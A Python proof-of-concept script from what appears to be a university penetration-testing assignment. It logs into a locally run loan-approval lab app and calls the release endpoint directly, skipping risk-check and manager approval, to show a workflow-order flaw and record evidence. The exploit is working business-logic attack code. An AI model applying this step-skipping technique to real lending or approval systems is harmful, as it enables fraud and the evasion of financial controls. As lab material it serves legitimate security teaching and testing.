"""
Workflow-bypass demonstration against the local loan-approval lab target.

PURPOSE
    Authorised academic penetration-testing lab (UOWD, Assessment Task 3).
    This script talks ONLY to the lab target on 127.0.0.1:5000, which the
    authors built and run themselves. It shows the known workflow-order flaw:
    a loan can reach FUNDED without the risk-check and manager-approval steps.

WHAT IT DOES
    1. Logs in as a seeded test user.
    2. Applies for a loan (state becomes APPLIED).
    3. Skips risk-check and approval, and calls release directly.
    4. Confirms the loan is now FUNDED.
    It prints each step and also writes a timestamped transcript to
    evidence_workflow_bypass.txt for the report.

It uses only the Python standard library, so there is nothing to install.
"""

import datetime
import json
import urllib.error
import urllib.request

BASE = "http://127.0.0.1:5000"
EVIDENCE_FILE = "evidence_workflow_bypass.txt"

# Collects every printed line so the same transcript is saved to a file.
_transcript = []


def log(line=""):
    print(line)
    _transcript.append(line)


def call(method, path, token=None, body=None):
    """Make one HTTP request to the lab target and return (status, json)."""
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req) as resp:
            return resp.status, json.loads(resp.read().decode())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read().decode())
    except urllib.error.URLError:
        log("ERROR: could not reach the target. Is app.py running in the other")
        log("       terminal, showing 'Running on http://127.0.0.1:5000'?")
        raise SystemExit(1)


def main():
    stamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    log("=== Workflow-bypass demonstration (authorised local lab, 127.0.0.1) ===")
    log(f"Run time: {stamp}")
    log("")

    # Step A: authenticate as a normal applicant.
    log("Step A: log in as alice (a normal applicant)")
    status, data = call("POST", "/login",
                        body={"username": "alice", "password": "alice-lab-pw"})
    token = data.get("token")
    log(f"        -> HTTP {status}, received a valid token: {bool(token)}")
    log("")

    # Step B: apply for a loan. The correct next steps would be risk-check,
    # then manager approval, then release.
    log("Step B: apply for a loan of 7500")
    status, data = call("POST", "/loans", token=token, body={"amount": 7500})
    loan_id = data["loan_id"]
    log(f"        -> HTTP {status}, loan id {loan_id}, status {data['status']}")
    log("        Correct process from here: risk-check -> approve -> release")
    log("")

    # Step C: the bypass. Skip risk-check and approval; call release directly.
    log("Step C: SKIP risk-check and approval, call release directly")
    status, data = call("POST", f"/loans/{loan_id}/release", token=token)
    log(f"        -> HTTP {status}, status now {data['status']}")
    log(f"        server message: {data.get('message')}")
    log("")

    # Step D: confirm the final state independently.
    log("Step D: confirm final state")
    status, data = call("GET", f"/loans/{loan_id}", token=token)
    log(f"        -> loan {loan_id} final status: {data['status']}")
    log("")

    # Verdict.
    funded = data["status"] == "FUNDED"
    log("RESULT:")
    if funded:
        log(f"        Loan {loan_id} went APPLIED -> FUNDED with no risk-check")
        log("        and no manager approval. Only two calls were made: apply")
        log("        and release. The server never enforced the step order.")
        log("        Workflow-order flaw CONFIRMED.")
    else:
        log(f"        Loan {loan_id} is {data['status']}, not FUNDED. The bypass")
        log("        did not work. If you are running the secure version, this")
        log("        is the expected 'after' result.")
    log("")

    with open(EVIDENCE_FILE, "w", encoding="utf-8") as fh:
        fh.write("\n".join(_transcript) + "\n")
    log(f"Transcript saved to {EVIDENCE_FILE}")


if __name__ == "__main__":
    main()
